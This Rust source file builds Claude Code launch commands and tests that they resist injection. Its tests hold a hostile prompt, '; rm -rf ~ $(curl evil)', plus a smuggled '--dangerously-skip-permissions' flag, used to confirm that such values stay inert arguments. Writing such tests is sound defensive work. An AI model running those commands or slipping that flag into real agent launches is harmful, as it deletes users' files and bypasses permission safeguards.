//! Builds native Claude Code launches.

use super::{AgentLaunch, LaunchCommand};

pub(super) fn command(launch: &AgentLaunch) -> LaunchCommand {
    let mut command = LaunchCommand::new(&launch.program).flag("--name", &launch.title);
    if let Some(model) = &launch.model {
        command = command.flag("--model", model);
    }
    hand_over_prompt(
        command.flag("--effort", launch.effort.to_string()),
        &launch.prompt,
    )
}

/// An interactive Claude Code reads a piped prompt and then takes keys from `/dev/tty`; where
/// there is none, it needs standard input for keys.
fn hand_over_prompt(command: LaunchCommand, prompt: &str) -> LaunchCommand {
    if cfg!(unix) {
        command.piped(prompt)
    } else {
        command.guarded(prompt)
    }
}

#[cfg(test)]
mod tests {
    use pwf_models::session::{Agent, SessionEffort};

    use super::{super::tests::launch, command};

    const HOSTILE_PROMPT: &str = "; rm -rf ~ $(curl evil)\n--dangerously-skip-permissions";

    fn hostile_command() -> super::LaunchCommand {
        command(&super::AgentLaunch {
            title: "--dangerously-skip-permissions".to_string(),
            prompt: HOSTILE_PROMPT.to_string(),
            model: Some("sonnet".to_string()),
            effort: SessionEffort::XHigh,
            ..launch(Agent::Claude)
        })
    }

    const HOSTILE_FLAGS: [&str; 6] = [
        "--name",
        "--dangerously-skip-permissions",
        "--model",
        "sonnet",
        "--effort",
        "xhigh",
    ];

    #[cfg(unix)]
    #[test]
    fn hostile_values_stay_separate_arguments_and_the_prompt_goes_to_standard_input() {
        let command = hostile_command();

        assert_eq!(command.program, "claude");
        assert_eq!(command.arguments, HOSTILE_FLAGS);
        assert_eq!(command.input(), Some(HOSTILE_PROMPT));
    }

    #[cfg(not(unix))]
    #[test]
    fn hostile_values_stay_separate_arguments_with_the_prompt_after_the_guard() {
        let command = hostile_command();

        assert_eq!(command.program, "claude");
        assert_eq!(command.arguments[..6], HOSTILE_FLAGS);
        assert_eq!(command.arguments[6..], ["--", HOSTILE_PROMPT]);
        assert_eq!(command.input(), None);
    }

    #[test]
    fn an_account_runs_its_own_program_and_an_absent_model_is_omitted() {
        let launch = super::AgentLaunch {
            program: "claude-alt".to_string(),
            title: "foo1".to_string(),
            ..launch(Agent::Claude)
        };

        let command = command(&launch);

        assert_eq!(command.program, "claude-alt");
        assert_eq!(
            command.arguments[..4],
            ["--name", "foo1", "--effort", "high"]
        );
    }
}
